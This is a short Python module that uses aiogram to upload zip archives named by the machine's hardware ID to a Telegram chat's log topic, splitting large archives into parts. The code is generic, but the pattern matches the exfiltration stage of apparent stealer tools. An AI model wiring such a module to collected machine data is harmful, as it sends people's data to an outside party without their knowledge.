# sender.py
from aiogram.types import BufferedInputFile
from config import LOG_TOPIC_ID, ZIP_LIMIT
from utils import hwid

async def send_zip(bot, chat_id: int, data: bytes, label: str):
    name = f"{hwid()}_{label}.zip"
    if len(data) <= ZIP_LIMIT:
        doc = BufferedInputFile(data, filename=name)
        await bot.send_document(
            chat_id, doc,
            message_thread_id=LOG_TOPIC_ID
        )
        return
    part = 1
    for i in range(0, len(data), ZIP_LIMIT):
        chunk = data[i:i + ZIP_LIMIT]
        doc = BufferedInputFile(chunk, filename=f"{name}.part{part}")
        await bot.send_document(
            chat_id, doc,
            message_thread_id=LOG_TOPIC_ID
        )
        part += 1
